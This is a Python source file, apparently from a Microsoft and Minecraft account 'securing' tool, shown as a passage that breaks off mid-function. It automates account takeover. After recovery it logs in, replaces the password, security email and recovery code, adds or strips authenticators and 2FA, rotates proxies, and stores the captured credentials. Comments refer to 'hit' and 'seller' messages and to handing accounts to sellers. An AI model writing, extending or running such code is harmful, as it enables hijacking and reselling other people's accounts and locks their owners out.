from securing.utils.login_authenticator import login_authenticator
from securing.utils.cookies.get_livedata import livedata
from securing.utils.cookies.safe_cookies import has_cookie
from securing.utils.security.recovery import recover, verify_password_works, RecoverError
from securing.utils.security.password_gen import generate_ms_password
from securing.utils.cookies.get_email_code import get_email_code
from securing.utils.login_pwd import login_pwd
from securing.secure import startSecuringAccount
from securing.auth.send_auth import send_auth
from securing.auth.get_msaauth import get_msaauth
from securing.auth.handle_redirects import handle_redirects, get_data
from securing.auth.polish_host import polish_host

from securing.build_embeds import build_account_embeds, build_failure_embed
from securing.auth.initial_session import get_session
from securing.auth.account_status import get_account_lock_reason
from securing.utils.secure import secure
from securing.account_filters import rejection_reason
from securing.utils.proxy import (
    close_session,
    format_exception_reason,
    is_proxy_transport_error,
    run_with_proxy_retry,
)

from database.database import DBConnection
from time import time
from typing import Awaitable, Callable
import asyncio
import logging
import json
import re
import uuid

config = json.load(open("config/config.json", "r"))

# Called right after RecoverUser succeeds so the user has credentials even if
# the later OTP/polish/secure steps hang.
CredentialsNotify = Callable[[dict], Awaitable[None]]


async def _notify_credentials(on_credentials: CredentialsNotify | None, payload: dict) -> None:
    if not on_credentials:
        return
    try:
        await on_credentials(payload)
    except Exception:
        logging.exception("on_credentials notify failed for %s", payload.get("email"))


def _password_login_page_hint(page: str) -> str:
    """Short diagnostic from the password-login HTML for logs / failure reasons."""
    lower = (page or "").lower()
    if "bad user credential" in lower or "too many signin attempts" in lower:
        return "Microsoft rejected password login (bad credential or too many attempts)."
    if "interrupt/passkey" in lower or "fido" in lower:
        return "Password login hit a passkey/FIDO interrupt and never reached MSAAUTH."
    if "that password is incorrect" in lower or "account or password is incorrect" in lower:
        return "Password was rejected as incorrect during login."
    title_m = re.search(r"<title[^>]*>(.*?)</title>", page or "", re.I | re.DOTALL)
    title = re.sub(r"\s+", " ", title_m.group(1)).strip()[:80] if title_m else "unknown"
    return f"Password login page did not yield MSAAUTH (title={title!r})."


async def _secure_after_password_login(
    session,
    email: str,
    password: str,
    rextra: dict,
    *,
    elapsed: float = 0.0,
    on_progress=None,
    totp_secret: str | None = None,
    use_authenticator: bool = False,
) -> dict:
    """Finish securing using the new password (no OTP).

    Used as fallback when security-email OTP does not arrive after RecoverUser.
    On MSAAUTH failure returns failed=True (no further OTP retry from here).
    """
    def _progress(message: str) -> None:
        if on_progress is not None:
            try:
                on_progress(message)
            except Exception:
                logging.exception("progress callback failed")
    msaauth = None
    if totp_secret or use_authenticator:
        _progress(
            "Logging in with password + authenticator…"
            if totp_secret
            else "Logging in with password…"
        )
        from securing.utils.login_authenticator import login_authenticator

        res = await login_authenticator(
            session,
            email,
            {"password": password, "auth_secret": totp_secret or ""},
        )
        if res is not True:
            return _failure_result(
                email,
                str(res or "Password login failed."),
                security_email=rextra.get("security_email"),
                password=password,
                recovery_code=rextra.get("recovery_code"),
                error=str(res),
                fallback_otp=True,
            )
        print("[+] - Got MSAAUTH (password/authenticator path)")
        msaauth = {"_cookies_only": True}
    else:
        _progress("Logging in with the new password…")
        live = await livedata(session)
        page = await login_pwd(session, email, live["urlPost"], password, live["ppft"])
        logging.info(
            "password path login_pwd for %s: len=%s snippet=%r",
            email,
            len(page or ""),
            (page or "")[:500],
        )

        msaauth = get_data(page)
        if not msaauth:
            handled = await handle_redirects(session, page)
            if handled == "Family":
                return _failure_result(
                    email,
                    "Account is Family Locked.",
                    security_email=rextra.get("security_email"),
                    password=password,
                    recovery_code=rextra.get("recovery_code"),
                )
            if isinstance(handled, dict) and handled.get("urlPost"):
                msaauth = handled
            elif isinstance(handled, str):
                logging.info(
                    "password path after handle_redirects for %s: len=%s snippet=%r",
                    email,
                    len(handled),
                    handled[:500],
                )
                msaauth = get_data(handled)

    if not msaauth or not msaauth.get("urlPost"):
        # Session cookie alone can be enough after password verify — cookies-only polish
        if (
            has_cookie(session, "__Host-MSAAUTH")
            or has_cookie(session, "__Host-MSAAUTHP")
            or has_cookie(session, "MSPAuth")
        ):
            logging.warning(
                "password path has MSAAUTH cookies but no urlPost for %s — cookies-only polish",
                email,
            )
            msaauth = {"_cookies_only": True}
        else:
            hint = _password_login_page_hint(page)
            logging.error(
                "password path MSAAUTH missing for %s — %s cookies=%s",
                email,
                hint,
                [c.name for c in session.cookies.jar][:30],
            )
            return _failure_result(
                email,
                # Keep the historical reason string; fallback_otp drives retry.
                "Password login did not establish an MSAAUTH session.",
                security_email=rextra.get("security_email"),
                password=password,
                recovery_code=rextra.get("recovery_code"),
                error=hint,
                fallback_otp=True,
            )

    if msaauth.get("_cookies_only"):
        print("[+] - Got MSAAUTH (password path, cookies-only)")
    else:
        print("[+] - Got MSAAUTH (password path)")
    try:
        await polish_host(session, msaauth)
    except Exception:
        logging.exception("polish_host failed on password path")
        print("[!] - polish_host raised; continuing with existing cookies")
    print("[~] - Polished MSAAUTH")

    account_info = {
        "microsoft": {
            "email": email,
            "security_email": rextra.get("security_email", "Couldn't Change!"),
            "password": password,
            "recovery_code": rextra.get("recovery_code", "Couldn't Change!"),
            "auth_secret": totp_secret or "Disabled",
            "firstName": "Failed to Get",
            "lastName": "Failed to Get",
            "fullName": "Failed to Get",
            "region": "Failed to Get",
            "birthday": "Failed to Get",
            "language": "Failed to Get",
            "family": [],
            "devices": [],
            "cards": [],
            "subscriptions": {"active": [], "canceled": [], "commercial": []},
            "phones": [],
        },
        "minecraft": {
            "name": "No Minecraft",
            "method": "Not purchased",
            "gamertag": "Not Found",
            "uchange": "0 Days",
            "capes": "No capes",
            "SSID": False,
        },
    }

    try:
        from securing.utils.cookies.safe_cookies import has_cookie

        _amc_ready = has_cookie(session, "AMCSecAuth") or has_cookie(
            session, "AMCSecAuthJWT"
        )
    except Exception:
        _amc_ready = True
    if not _amc_ready:
        _progress("Completing Microsoft sign-in verification…")
        try:
            from securing.utils.security.browser_alias import (
                browser_warm_amc_session,
            )

            _warmed = await browser_warm_amc_session(
                session,
                password=password,
                totp_secret=totp_secret,
                account_email=email,
                security_email=rextra.get("security_email"),
            )
        except Exception:
            logging.exception("browser AMC warm failed for %s", email)
            _warmed = False
        if not _warmed:
            if getattr(session, "_amc_auth_rate_limited", False):
                _reason = (
                    "Microsoft temporarily rate-limited sign-in attempts "
                    "(80041002 — too many repeated attempts). Wait a few "
                    "minutes, then retry."
                )
            else:
                _reason = (
                    "Could not complete Microsoft account sign-in "
                    "verification. Retry the flow."
                )
            return _failure_result(
                email,
                _reason,
                security_email=rextra.get("security_email"),
                password=password,
                recovery_code=rextra.get("recovery_code"),
                error=_reason,
                credentials_changed=False,
            )

    _progress("Finishing account security settings…")
    secured = await secure(
        session=session,
        recovery=False,
        account_info=account_info,
        command=True,
        requested_primary_alias=rextra.get("primary_alias"),
        on_progress=on_progress,
    )

    reject = rejection_reason(secured)
    if reject:
        print(f"[X] - Rejected account: {reject}")
        logging.warning("Rejected secured account %s: %s", email, reject)
        secured_ms = (secured or {}).get("microsoft") or {}
        # Prefer post-secure secrets (authoritative) over pre-secure rextra
        return _failure_result(
            email,
            reject,
            security_email=(
                secured_ms.get("security_email")
                or rextra.get("security_email")
            ),
            password=secured_ms.get("password") or password,
            recovery_code=(
                secured_ms.get("recovery_code")
                or rextra.get("recovery_code")
            ),
            credentials_changed=True,
            primary_email=secured_ms.get("email") or email,
        )

    from securing.ban_checks import apply_ban_checks

    ban_reject = await apply_ban_checks(secured)
    if ban_reject:
        print(f"[X] - Banned account: {ban_reject}")
        logging.warning("Ban-check rejected %s: %s", email, ban_reject)
        secured_ms = (secured or {}).get("microsoft") or {}
        return _failure_result(
            email,
            ban_reject,
            security_email=(
                secured_ms.get("security_email")
                or rextra.get("security_email")
            ),
            password=secured_ms.get("password") or password,
            recovery_code=(
                secured_ms.get("recovery_code")
                or rextra.get("recovery_code")
            ),
            credentials_changed=True,
            primary_email=secured_ms.get("email") or email,
        )

    account_id = uuid.uuid4().hex
    with DBConnection() as db:
        db.add_secured_account(account_id, secured)

    return await build_account_embeds(secured, elapsed, account_id)


def _failure_result(
    email: str,
    reason: str,
    *,
    security_email: str | None = None,
    password: str | None = None,
    recovery_code: str | None = None,
    error: str | None = None,
    fallback_otp: bool = False,
    fallback_password: bool = False,
    credentials_changed: bool = False,
    primary_email: str | None = None,
    primary_alias_replaced: bool | None = None,
) -> dict:
    # Only surface generated password/security email when RecoverUser actually succeeded
    # (or a later step failed after password change). Otherwise they mislead sellers.
    # On give-back after primary replace, pass primary_email so sellers get sunny@.
    original = (email or "").strip()
    current_primary = (primary_email or "").strip() or original
    replaced = primary_alias_replaced
    if replaced is None:
        replaced = bool(
            current_primary
            and original
            and current_primary.lower() != original.lower()
        )
    if credentials_changed:
        ms = {
            "email": current_primary,
            "security_email": security_email or "Couldn't Change!",
            "password": password or "Couldn't Change!",
            "recovery_code": recovery_code or "Couldn't Change!",
            "original_email": original,
            "primary_alias_replaced": replaced,
        }
    else:
        ms = {
            "email": current_primary,
            "security_email": "Couldn't Change!",
            "password": "Couldn't Change!",
            "recovery_code": recovery_code or "Couldn't Change!",
            "original_email": original,
            "primary_alias_replaced": replaced,
        }
    detail = error or reason
    # Failure = account returned: include new primary when already changed.
    # Success seller embeds still hide sunny (build_account_embeds).
    fail_embed = build_failure_embed(
        email,
        ms,
        reason,
        error=detail,
        credentials_changed=credentials_changed,
    )
    return {
        "failed": True,
        "reason": reason,
        "error": detail,
        "fallback_otp": fallback_otp,
        "fallback_password": fallback_password,
        "credentials_changed": credentials_changed,
        "microsoft": ms,
        "hit_embed": fail_embed,
        "seller_embed": fail_embed,
    }


def _flowtoken_from_auth(info: dict) -> tuple[str | None, str | None]:
    if not info:
        return None, "Microsoft login check returned no response."

    if info.get("type") == "authenticator":
        return None, "Account requires Microsoft Authenticator — email OTP is not available for this login step."

    if info.get("otc_error"):
        return None, str(info["otc_error"])

    response = info.get("response") if isinstance(info.get("response"), dict) else info
    credentials = response.get("Credentials", {}) if isinstance(response, dict) else {}
    proofs = credentials.get("OtcLoginEligibleProofs")

    if not proofs:
        auth_type = info.get("type", "unknown")
        return None, f"No email OTP method available after recovery (auth type: {auth_type})."

    return proofs[0]["data"], None


def _usable_stored_secret(row: dict) -> str | None:
    value = str(row.get("ms_auth_secret") or "").strip()
    if not value or value.lower() in {
        "disabled",
        "failed",
        "unknown",
        "none",
        "false",
        "couldn't change!",
    }:
        return None
    return value


def _usable_stored_password(row: dict) -> str | None:
    from securing.utils.security.force_password import strip_unverified

    value = strip_unverified(str(row.get("ms_password") or ""))
    if not value or value in {"Couldn't Change!", "Unknown", "Failed"}:
        return None
    return value


def _bind_otp_provider(otp_provider) -> None:
    if otp_provider is not None:
        from securing.utils.cookies.get_email_code import set_otp_provider

        set_otp_provider(otp_provider)


async def _login_existing_account(
    row: dict,
    *,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
):
    """Log in to an already-secured account.

    Tries stored authenticator (password + auth_secret) first, then security
    email OTP (dashboard prompt), then password-only login. Returns
    ``(session, method, reason)``; on success caller owns/closes the session.
    """
    def _progress(message: str) -> None:
        if on_progress is not None:
            try:
                on_progress(message)
            except Exception:
                logging.exception("existing account login progress callback failed")

    _bind_otp_provider(otp_provider)

    email = str(row.get("ms_email") or "").strip()
    security_email = str(row.get("ms_security_email") or "").strip()
    password = _usable_stored_password(row)
    secret = _usable_stored_secret(row)

    if not email or "@" not in email:
        return None, None, "Account has no stored Microsoft email."
    if not password and not secret and (not security_email or "@" not in security_email):
        return None, None, "Account has no usable stored password, authenticator, or security email for login."

    resolved_proxy = proxy
    try:
        from securing.utils.proxy import ensure_healthy_account_proxy

        _progress("Checking proxy health…")
        resolved_proxy = await ensure_healthy_account_proxy(
            email, proxy_line=proxy, label=row.get("mc_name")
        )
    except Exception as exc:
        logging.warning("proxy preflight failed for %s: %s", email, exc)

    def _new_session():
        return get_session(proxy_line=resolved_proxy, email=email)

    try:
        session = _new_session()
    except Exception as exc:
        return None, None, f"Could not create Microsoft session: {format_exception_reason(exc)}"

    errors: list[str] = []
    _progress("Logging in to Microsoft account…")

    async def _run_attempt(label: str, login_fn):
        nonlocal session
        if session is None:
            try:
                session = _new_session()
            except Exception as exc:
                return None, f"Could not create Microsoft session: {format_exception_reason(exc)}"
        try:
            result, session = await run_with_proxy_retry(
                session,
                login_fn,
                new_session=_new_session,
                attempts=4,
                rotate_ssid_after=2,
                label=label,
                email=email,
            )
        except Exception as exc:
            reason = format_exception_reason(exc)
            try:
                await close_session(session)
            except Exception:
                pass
            session = None
            return None, reason
        if isinstance(result, dict) and result.get("ok"):
            return session, None
        reason = result.get("reason") if isinstance(result, dict) else None
        try:
            await close_session(session)
        except Exception:
            pass
        session = None
        return None, reason or f"{label} failed."

    if secret and password:
        _progress("Logging in with authenticator…")

        async def _totp_login(s):
            result = await login_authenticator(
                session=s,
                email=email,
                data={"password": password, "auth_secret": secret},
            )
            if result is True:
                return {"ok": True}
            return {
                "ok": False,
                "reason": str(result or "Authenticator login failed."),
            }

        got, reason = await _run_attempt("lifecycle-totp-login", _totp_login)
        if got is not None:
            return got, "totp", None
        errors.append(f"authenticator: {reason}")

    if security_email and "@" in security_email:
        async def _otp_login(s):
            _progress("Requesting Microsoft login code…")
            info = await send_auth(s, email, security_email)
            flowtoken, auth_error = _flowtoken_from_auth(info)
            if auth_error:
                return {"ok": False, "reason": auth_error}
            _progress(
                "Waiting for OTP code (90s) — enter the code in the dashboard when it arrives"
            )
            since = time()
            code = await get_email_code(security_email, timeout=90, since=since)
            if not code:
                return {
                    "ok": False,
                    "reason": (
                        "Timed out waiting for email OTP (90s). "
                        "Start the action again to request a new code."
                    ),
                }
            _progress("Logging in with email OTP…")
            live = await livedata(s)
            msaauth = await get_msaauth(
                s, email, flowtoken, live, code, live.get("ppft")
            )
            if msaauth == "Family":
                return {"ok": False, "reason": "Account is Family Locked."}
            if msaauth == "Recovery":
                return {
                    "ok": False,
                    "reason": "Account requires Microsoft account recovery.",
                }
            if isinstance(msaauth, dict) and msaauth.get("_error"):
                return {"ok": False, "reason": str(msaauth["_error"])}
            if not msaauth:
                return {
                    "ok": False,
                    "reason": (
                        "Login failed — no MSAAUTH session "
                        "(OTP may be wrong or expired)."
                    ),
                }
            try:
                await polish_host(s, msaauth)
            except Exception:
                logging.exception("polish_host failed in lifecycle OTP login")
            return {"ok": True}

        got, reason = await _run_attempt("lifecycle-otp-login", _otp_login)
        if got is not None:
            return got, "otp", None
        errors.append(f"email otp: {reason}")

    if password:
        _progress("Trying password login (no OTP)…")

        async def _password_login(s):
            live = await livedata(s)
            page = await login_pwd(
                s, email, live["urlPost"], password, live["ppft"]
            )
            lower = (page or "").lower()
            if "help us protect your account" in lower or "i5600" in lower:
                return {
                    "ok": False,
                    "reason": (
                        "Password login requires Microsoft email verification "
                        "(i5600) — still needs the email OTP."
                    ),
                }
            msaauth = get_data(page)
            if not msaauth:
                handled = await handle_redirects(s, page)
                if handled == "Family":
                    return {"ok": False, "reason": "Account is Family Locked."}
                if isinstance(handled, dict) and handled.get("urlPost"):
                    msaauth = handled
                elif isinstance(handled, str):
                    msaauth = get_data(handled)
            if not msaauth or not msaauth.get("urlPost"):
                if (
                    has_cookie(s, "__Host-MSAAUTH")
                    or has_cookie(s, "__Host-MSAAUTHP")
                    or has_cookie(s, "MSPAuth")
                ):
                    msaauth = {"_cookies_only": True}
                else:
                    return {
                        "ok": False,
                        "reason": "Password login did not establish a session.",
                    }
            try:
                await polish_host(s, msaauth)
            except Exception:
                logging.exception("polish_host failed in lifecycle password login")
            return {"ok": True}

        got, reason = await _run_attempt("lifecycle-password-login", _password_login)
        if got is not None:
            return got, "password", None
        errors.append(f"password: {reason}")

    if session is not None:
        try:
            await close_session(session)
        except Exception:
            pass
    detail = "; ".join(str(e) for e in errors if e) or "Login failed."
    return None, None, detail


def _action_failure(row: dict, reason: str, action: str | None = None) -> dict:
    result = {
        "failed": True,
        "reason": reason,
        "error": reason,
        "account_id": row.get("account_id"),
    }
    if action:
        result["action"] = action
    return result


async def remove_totp_secure(
    account_id: str,
    *,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
) -> dict:
    """Log in to an existing secured account and remove its TOTP authenticator."""
    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("remove_totp progress callback failed")

    with DBConnection() as db:
        row = db.get_secured_account(account_id)
    if not row:
        return {
            "failed": True,
            "reason": "Account not found.",
            "error": "Account not found.",
            "account_id": account_id,
        }

    session, method, reason = await _login_existing_account(
        row,
        proxy=proxy,
        otp_provider=otp_provider,
        on_progress=on_progress,
    )
    if session is None:
        return _action_failure(row, reason or "Login failed.", "remove_totp")

    try:
        from securing.utils.security.sync_account import bootstrap_proofs_session
        from securing.utils.security.account_actions import (
            disable_tfa_requirement,
            remove_totp_proofs,
        )

        _progress(f"Logged in ({method}) — preparing Microsoft security session…")
        tokens, apicanary = await bootstrap_proofs_session(session, on_progress)
        if not apicanary:
            return _action_failure(
                row,
                "Could not establish account.live.com proof session (apiCanary missing).",
                "remove_totp",
            )

        _progress("Disabling the 2FA requirement…")
        tfa_disabled, tfa_error = await disable_tfa_requirement(session, apicanary)
        if tfa_disabled:
            _progress("2FA requirement disabled")
        else:
            _progress(
                "2FA requirement disable reported: "
                f"{tfa_error or 'no change (it may already be off)'}"
            )

        _progress("Removing authenticator proof(s)…")
        res = await remove_totp_proofs(session, apicanary)
        removed = list(res.get("removed") or [])
        failed = list(res.get("failed") or [])
        if not removed and not failed:
            return _action_failure(
                row,
                str(res.get("error") or "No authenticator/TOTP proof found on account."),
                "remove_totp",
            )
        if failed:
            return _action_failure(
                row,
                f"Removed {len(removed)} authenticator(s), but {len(failed)} failed: "
                + ", ".join(failed[:3]),
                "remove_totp",
            )

        with DBConnection() as db:
            db.set_account_auth_secret(account_id, "Disabled")
        secure_log = row.get("ms_secure_log")
        secure_log = dict(secure_log) if isinstance(secure_log, dict) else {}
        secure_log.setdefault("removed", {})["totp_proofs"] = removed
        with DBConnection() as db:
            db.update_account_sync(account_id, secure_log=secure_log)

        _progress(f"Removed {len(removed)} authenticator proof(s)")
        return {
            "account_id": account_id,
            "minecraft": {"name": row.get("mc_name") or "No Minecraft"},
            "action": "remove_totp",
            "auth_secret": "Disabled",
            "removed": removed,
            "tfa_disabled": bool(tfa_disabled),
            "tfa_error": tfa_error,
        }
    except Exception as exc:
        logging.exception("remove_totp_secure failed for %s", row.get("ms_email"))
        reason = format_exception_reason(exc)
        if is_proxy_transport_error(exc):
            reason = f"Network/proxy error ({reason}). Retry the action."
        return _action_failure(row, reason, "remove_totp")
    finally:
        try:
            await close_session(session)
        except Exception:
            pass


async def set_tfa_secure(
    account_id: str,
    *,
    enabled: bool,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
) -> dict:
    """Toggle the 2FA requirement on/off without adding/removing a TOTP proof."""
    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("set_tfa progress callback failed")

    with DBConnection() as db:
        row = db.get_secured_account(account_id)
    if not row:
        return {
            "failed": True,
            "reason": "Account not found.",
            "error": "Account not found.",
            "account_id": account_id,
        }

    session, method, reason = await _login_existing_account(
        row,
        proxy=proxy,
        otp_provider=otp_provider,
        on_progress=on_progress,
    )
    if session is None:
        return _action_failure(row, reason or "Login failed.", "set_tfa")

    try:
        from securing.utils.security.account_actions import (
            disable_tfa_requirement,
            enable_tfa_requirement,
        )

        from securing.utils.security.sync_account import bootstrap_proofs_session

        _progress(f"Logged in ({method}) — preparing Microsoft security session…")
        tokens, apicanary = await bootstrap_proofs_session(session, on_progress)

        if enabled:
            _progress("Enabling the 2FA requirement using the existing authenticator…")
            ok, error = await enable_tfa_requirement(session)
        else:
            _progress("Disabling the 2FA requirement…")
            ok, error = await disable_tfa_requirement(session, apicanary)

        if not ok:
            return _action_failure(
                row,
                error or "Microsoft rejected the 2FA requirement change.",
                "set_tfa",
            )

        _progress(
            "2FA requirement enabled" if enabled else "2FA requirement disabled"
        )
        return {
            "account_id": account_id,
            "minecraft": {"name": row.get("mc_name") or "No Minecraft"},
            "action": "set_tfa",
            "tfa_enabled": bool(enabled),
        }
    except Exception as exc:
        logging.exception("set_tfa_secure failed for %s", row.get("ms_email"))
        reason = format_exception_reason(exc)
        if is_proxy_transport_error(exc):
            reason = f"Network/proxy error ({reason}). Retry the action."
        return _action_failure(row, reason, "set_tfa")
    finally:
        try:
            await close_session(session)
        except Exception:
            pass


async def change_password_secure(
    account_id: str,
    *,
    new_password: str | None = None,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
) -> dict:
    """Change the Microsoft password for an existing secured account."""
    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("change_password progress callback failed")

    with DBConnection() as db:
        row = db.get_secured_account(account_id)
    if not row:
        return {
            "failed": True,
            "reason": "Account not found.",
            "error": "Account not found.",
            "account_id": account_id,
        }

    target_password = (new_password or "").strip() or generate_ms_password(16)
    if len(target_password) < 8:
        return _action_failure(
            row, "Password must be at least 8 characters.", "change_password"
        )
    if len(target_password) > 128:
        return _action_failure(
            row, "Password must be 128 characters or fewer.", "change_password"
        )

    old_password = _usable_stored_password(row)
    session, method, reason = await _login_existing_account(
        row,
        proxy=proxy,
        otp_provider=otp_provider,
        on_progress=on_progress,
    )
    if session is None:
        return _action_failure(row, reason or "Login failed.", "change_password")

    try:
        from securing.utils.security.change_password import (
            change_password_authenticated,
        )
        from securing.utils.security.recovery import verify_password_works
        from securing.utils.security.sync_account import bootstrap_proofs_session

        _progress(f"Logged in ({method}) — changing Microsoft password…")
        await bootstrap_proofs_session(session, on_progress)
        changed = await change_password_authenticated(
            session,
            target_password,
            current_password=old_password,
        )
        if not changed:
            changed = await change_password_authenticated(session, target_password)
        if not changed:
            return _action_failure(
                row,
                "Microsoft rejected the password change request.",
                "change_password",
            )

        _progress("Verifying the new password…")
        email = str(row.get("ms_email") or "").strip()
        verified = False
        try:
            probe = get_session(proxy_line=proxy, email=email)
            try:
                status = await verify_password_works(probe, email, target_password)
                if status != "ok":
                    status = await verify_password_works(
                        probe, email, target_password, settle_delay=8.0
                    )
            finally:
                try:
                    await close_session(probe)
                except Exception:
                    pass
            if status == "bad":
                return _action_failure(
                    row,
                    "Microsoft accepted the request but the new password did not verify. "
                    "Stored password was left unchanged.",
                    "change_password",
                )
            verified = status == "ok"
        except Exception:
            logging.exception("change_password verification failed for %s", email)
            verified = False

        with DBConnection() as db:
            db.set_account_password(account_id, target_password)
        _progress(
            "Password changed and verified"
            if verified
            else "Password changed (verification inconclusive)"
        )
        return {
            "account_id": account_id,
            "minecraft": {"name": row.get("mc_name") or "No Minecraft"},
            "action": "change_password",
            "password": target_password,
            "verified": verified,
        }
    except Exception as exc:
        logging.exception("change_password_secure failed for %s", row.get("ms_email"))
        reason = format_exception_reason(exc)
        if is_proxy_transport_error(exc):
            reason = f"Network/proxy error ({reason}). Retry the action."
        return _action_failure(row, reason, "change_password")
    finally:
        try:
            await close_session(session)
        except Exception:
            pass


async def sync_account_secure(
    account_id: str,
    *,
    proxy: str | None = None,
    otp_provider=None,
    on_progress=None,
) -> dict:
    """Log in and run sync_existing_account without adding a new TOTP."""
    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("sync_account progress callback failed")

    with DBConnection() as db:
        row = db.get_secured_account(account_id)
    if not row:
        return {
            "failed": True,
            "reason": "Account not found.",
            "error": "Account not found.",
            "account_id": account_id,
        }

    session, method, reason = await _login_existing_account(
        row,
        proxy=proxy,
        otp_provider=otp_provider,
        on_progress=on_progress,
    )
    if session is None:
        return _action_failure(row, reason or "Login failed.", "sync")

    try:
        from securing.utils.security.sync_account import (
            bootstrap_proofs_session,
            sync_existing_account,
        )

        _progress(f"Logged in ({method}) — syncing account data and cleanup…")
        tokens, apicanary = await bootstrap_proofs_session(session, on_progress)
        summary = await sync_existing_account(
            session,
            account_id,
            row,
            tokens=tokens,
            apicanary=apicanary,
            on_progress=on_progress,
        )
        return {
            "account_id": account_id,
            "minecraft": {"name": row.get("mc_name") or "No Minecraft"},
            "action": "sync",
            "sync": summary,
        }
    except Exception as exc:
        logging.exception("sync_account_secure failed for %s", row.get("ms_email"))
        reason = format_exception_reason(exc)
        if is_proxy_transport_error(exc):
            reason = f"Network/proxy error ({reason}). Retry the action."
        return _action_failure(row, reason, "sync")
    finally:
        try:
            await close_session(session)
        except Exception:
            pass


async def add_totp_secure(
    account_id: str,
    *,
    proxy: str | None = None,
    enable_tfa: bool = False,
    otp_provider=None,
    on_progress=None,
) -> dict:
    """Log in to an existing secured account and add a TOTP authenticator proof."""

    def _progress(message: str) -> None:
        if on_progress is None:
            return
        try:
            on_progress(message)
        except Exception:
            logging.exception("totp progress callback failed")

    with DBConnection() as db:
        row = db.get_secured_account(account_id)
    if not row:
        return {
            "failed": True,
            "reason": "Account not found.",
            "error": "Account not found.",
            "account_id": account_id,
        }

    email = str(row.get("ms_email") or "").strip()
    security_email = str(row.get("ms_security_email") or "").strip()
    password = str(row.get("ms_password") or "").strip()
    recovery_code = str(row.get("ms_recovery_code") or "").strip()

    if not email or "@" not in email:
        return {
            "failed": True,
            "reason": "Account has no stored Microsoft email.",
            "error": "missing email",
            "account_id": account_id,
        }
    if not security_email or "@" not in security_email:
        return {
            "failed": True,
            "reason": "Account has no stored security email.",
            "error": "missing security_email",
            "account_id": account_id,
        }
    if not password or password in ("Couldn't Change!", "Unknown", "Failed"):
        return {
            "failed": True,
            "reason": "Account has no usable stored password for login.",
            "error": "missing password",
            "account_id": account_id,
        }

    if otp_provider is not None:
        from securing.utils.cookies.get_email_code import set_otp_provider

        set_otp_provider(otp_provider)

    resolved_proxy = proxy
    try:
        from securing.utils.proxy import ensure_healthy_account_proxy

        _progress("Checking proxy health…")
        resolved_proxy = await ensure_healthy_account_proxy(
            email, proxy_line=proxy, label=row.get("mc_name")
        )
    except Exception as exc:
        logging.warning("TOTP proxy preflight failed for %s: %s", email, exc)

    def _new_session():
        return get_session(proxy_line=resolved_proxy, email=email)

    session = _new_session()
    _progress("Logging in to Microsoft account…")

    async def _otp_login(s):
        max_otp_rounds = 1
        otp_timeout_s = 90
        code = None
        flowtoken = None
        last_auth_error = None
        for round_i in range(1, max_otp_rounds + 1):
            _progress("Requesting Microsoft login code…")
            info = await send_auth(s, email, security_email)
            flowtoken, auth_error = _flowtoken_from_auth(info)
            if auth_error:
                last_auth_error = auth_error
                return _failure_result(
                    email,
                    auth_error,
                    security_email=security_email,
                    password=password,
                    recovery_code=recovery_code,
                    credentials_changed=False,
                )
            _progress(
                f"Waiting for OTP code ({otp_timeout_s}s) — enter the code in the dashboard when it arrives"
            )
            since = time()
            code = await get_email_code(
                security_email, timeout=otp_timeout_s, since=since
            )
            print(f"Got code - {code}")
            if code:
                break
            if round_i < max_otp_rounds:
                print(
                    f"[!] - OTP not received in {otp_timeout_s}s — "
                    "requesting another code..."
                )

        if not code:
            return _failure_result(
                email,
                last_auth_error
                or (
                    f"Timed out waiting for OTP ({otp_timeout_s}s). "
                    "Start the flow again to request a new code."
                ),
                security_email=security_email,
                password=password,
                recovery_code=recovery_code,
                credentials_changed=False,
            )

        live = await livedata(s)
        ppft = live["ppft"]
        _progress("Logging in with email OTP…")
        return await startSecuringAccount(
            session=s,
            email=email,
            device=flowtoken,
            ppft=ppft,
            code=code,
            recovery=False,
            rextra={
                "password": password,
                "security_email": security_email,
                "recovery_code": recovery_code,
            },
            command=True,
            on_progress=on_progress,
            totp_only=True,
            totp_enable_tfa=enable_tfa,
            totp_account_id=account_id,
        )

    async def _password_login(s):
        _progress("Trying password login (no OTP)…")
        live = await livedata(s)
        page = await login_pwd(s, email, live["urlPost"], password, live["ppft"])
        lower = (page or "").lower()
        if "help us protect your account" in lower or "i5600" in lower:
            return _failure_result(
                email,
                "Password login requires Microsoft email verification (i5600) — "
                "still needs the email OTP.",
                security_email=security_email,
                password=password,
                recovery_code=recovery_code,
                credentials_changed=False,
            )
        msaauth = get_data(page)
        if not msaauth:
            handled = await handle_redirects(s, page)
            if isinstance(handled, dict) and handled.get("urlPost"):
                msaauth = handled
            elif isinstance(handled, str):
                msaauth = get_data(handled)
        if not msaauth or not msaauth.get("urlPost"):
            if (
                has_cookie(s, "__Host-MSAAUTH")
                or has_cookie(s, "__Host-MSAAUTHP")
                or has_cookie(s, "MSPAuth")
            ):
                msaauth = {"_cookies_only": True}
            else:
                return _failure_result(
                    email,
                    "Password login did not establish a session.",
                    security_email=security_email,
                    password=password,
                    recovery_code=recovery_code,
                    credentials_changed=False,
                )
        await polish_host(s, msaauth)
        _progress("Syncing account data and cleanup…")
        tokens: dict = {}
        apicanary = None
        try:
            from securing.utils.security.sync_account import (
                bootstrap_proofs_session,
                sync_existing_account,
            )

            tokens, apicanary = await bootstrap_proofs_session(s, on_progress)
            await sync_existing_account(
                s,
                account_id,
                row,
                tokens=tokens,
                apicanary=apicanary,
                on_progress=on_progress,
            )
        except Exception as exc:
            logging.exception("totp password sync failed for %s", email)
            _progress(f"Account sync skipped ({exc.__class__.__name__})")
        _progress("Adding authenticator login method…")
        from securing.utils.security.add_authenticator import add_authenticator

        try:
            auth_secret = await add_authenticator(s, enable_tfa=enable_tfa)
        except Exception as exc:
            reason = f"Failed to add authenticator: {format_exception_reason(exc)}"
            return {
                "failed": True,
                "reason": reason,
                "error": reason,
                "totp_stage": "add_authenticator",
                "account_id": account_id,
            }
        with DBConnection() as db:
            db.set_account_auth_secret(account_id, auth_secret)
        _progress(
            "Authenticator added — 2FA requirement enabled"
            if enable_tfa
            else "Authenticator added — 2FA requirement left off"
        )
        return {
